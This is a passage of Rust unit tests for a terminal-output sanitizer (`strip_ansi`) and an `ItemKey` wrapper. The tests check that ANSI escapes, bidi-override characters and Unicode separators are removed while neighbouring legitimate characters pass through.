        assert_eq!(
            strip_ansi("a\x1b[0mb"),
            "ab",
            "an ANSI reset leaves no space"
        );
        // A trailing lone ESC (nothing after it to form a sequence) is likewise
        // dropped, leaving no space.
        assert_eq!(
            strip_ansi("ab\x1b"),
            "ab",
            "a trailing bare ESC leaves no space"
        );
        // The one control that DOES survive the first pass is `\n`, and only it
        // drives the collapse-to-space -- the asymmetry the whole CLI-224
        // rationale rests on.
        assert_eq!(
            strip_ansi("a\nb"),
            "a b",
            "newline is the sole survivor and becomes a space"
        );
    }

    // spec: DSC-95
    // NOTE: `ItemKey::display` is implemented as a direct call to
    // `strip_ansi(&self.0)`, so this assertion holds by construction for
    // every input -- it is a tautology today, not independent verification
    // that the sanitization is correct (that coverage lives in
    // `strip_ansi`'s own tests above). Its value is as a change-detector: if
    // `display()` were ever reimplemented to call something other than
    // `strip_ansi` (or to skip a field), this would catch the drift.
    #[test]
    fn item_key_display_matches_strip_ansi() {
        for raw in [
            "skill:review",
            "skill:evil\x1b[31mred\x1b[0m",
            "agent:pay\u{202E}oot",
            "rule:wo\u{200B}rd",
            "tool:a\nb",
            "",
        ] {
            let key = ItemKey::new(raw);
            assert_eq!(
                key.display(),
                strip_ansi(raw),
                "ItemKey::display() must equal strip_ansi() for {raw:?}"
            );
        }
    }

    // spec: DSC-95
    // `as_str()` returns the raw, unsanitized value unchanged -- it is the
    // identity accessor, not display.
    #[test]
    fn item_key_as_str_is_raw() {
        let raw = "skill:evil\x1b[31m";
        let key = ItemKey::new(raw);
        assert_eq!(key.as_str(), raw);
    }

    // spec: DSC-95
    // `ItemKey` compares and hashes as identity: two keys built from the same
    // raw string are equal and a `Borrow<str>`/`PartialEq<str>` lookup by the
    // raw string succeeds, so map/set membership call sites keep working.
    #[test]
    fn item_key_identity_equality_and_str_borrow() {
        use std::collections::HashSet;

        let a = ItemKey::new("skill:review");
        let b = ItemKey::new("skill:review");
        assert_eq!(a, b);
        assert_eq!(a, *"skill:review");
        assert_eq!("skill:review", a);

        let mut set: HashSet<ItemKey> = HashSet::new();
        set.insert(a.clone());
        assert!(set.contains("skill:review"));
    }

    #[test]
    fn strip_ansi_drops_bidi_and_separator_chars() {
        // spec: DSC-69 -- bidi-override code points and line/paragraph separators
        // are dropped so a curator-controlled message cannot spoof terminal output.

        // U+202E (RIGHT-TO-LEFT OVERRIDE) is the canonical bidi-spoof char.
        assert_eq!(
            strip_ansi("pay \u{202E}oot"),
            "pay oot",
            "RLO must be dropped"
        );
        // Full blocked range U+202A-U+202E.
        assert_eq!(
            strip_ansi("\u{202A}\u{202B}\u{202C}\u{202D}\u{202E}"),
            "",
            "bidi U+202A-202E must all be dropped"
        );
        // Full blocked range U+2066-U+2069.
        assert_eq!(
            strip_ansi("\u{2066}\u{2067}\u{2068}\u{2069}"),
            "",
            "isolate U+2066-2069 must all be dropped"
        );
        // U+2028 (LINE SEPARATOR) and U+2029 (PARAGRAPH SEPARATOR).
        assert_eq!(
            strip_ansi("line\u{2028}break"),
            "linebreak",
            "U+2028 must be dropped"
        );
        assert_eq!(
            strip_ansi("para\u{2029}sep"),
            "parasep",
            "U+2029 must be dropped"
        );
        // Plain ASCII and non-blocked Unicode are still passed through.
        assert_eq!(strip_ansi("hello\u{00e9}"), "hello\u{00e9}");
    }

    #[test]
    fn strip_ansi_preserves_chars_adjacent_to_blocked_ranges() {
        // spec: DSC-69 -- the blocked sets are the exact ranges U+202A-U+202E,
        // U+2066-U+2069, and the two separators U+2028/U+2029. Codepoints
        // immediately adjacent to those ranges are legitimate text and must pass
        // through; a widened range would be a regression that silently eats
        // normal content.

        // U+2027 (HYPHENATION POINT) sits just below the 2028/2029 separators.
        assert_eq!(
            strip_ansi("a\u{2027}b"),
            "a\u{2027}b",
            "U+2027 must pass through (below the separator block)"
        );
        // U+202F (NARROW NO-BREAK SPACE) sits just above the U+202A-202E block.
        assert_eq!(
            strip_ansi("a\u{202F}b"),
            "a\u{202F}b",
            "U+202F must pass through (above the bidi-override block)"
        );
        // U+2065, just below the U+2066-2069 isolate block, is a reserved
        // default-ignorable code point and is dropped (NS-75).
        assert_eq!(
            strip_ansi("a\u{2065}b"),
            "ab",
            "U+2065 is default-ignorable and must be dropped (NS-75)"
        );
        // U+206A-206F (the deprecated format controls) are themselves blocked by
        // NS-73, so the first pass-through code point above the isolate block is
        // U+2070.
        assert_eq!(
            strip_ansi("a\u{206A}b"),
            "ab",
            "U+206A is a deprecated format control and must be dropped (NS-73)"
        );
        assert_eq!(
            strip_ansi("a\u{2070}b"),
            "a\u{2070}b",
            "U+2070 must pass through (above the deprecated-format block)"
        );
    }

    #[test]
    fn strip_ansi_separator_at_every_position() {
        // spec: DSC-69 -- a separator must be dropped regardless of where it
        // appears: leading, interior, or trailing.
        assert_eq!(strip_ansi("\u{2028}tail"), "tail", "leading U+2028");
        assert_eq!(strip_ansi("mid\u{2028}dle"), "middle", "interior U+2028");
        assert_eq!(strip_ansi("head\u{2028}"), "head", "trailing U+2028");
        // A run consisting solely of separators collapses to empty.
        assert_eq!(
            strip_ansi("\u{2028}\u{2029}\u{2028}"),
            "",
            "only-separator run must be empty"
        );
    }

    #[test]
    fn strip_ansi_alternating_blocked_and_allowed() {
        // spec: DSC-69 -- interleaving blocked codepoints with allowed text must
        // drop only the blocked ones and keep the rest in order.
        assert_eq!(
            strip_ansi("a\u{202E}b\u{2066}c\u{2028}d\u{2069}e"),
            "abcde",
            "blocked chars removed, allowed text preserved in order"
        );
    }
}
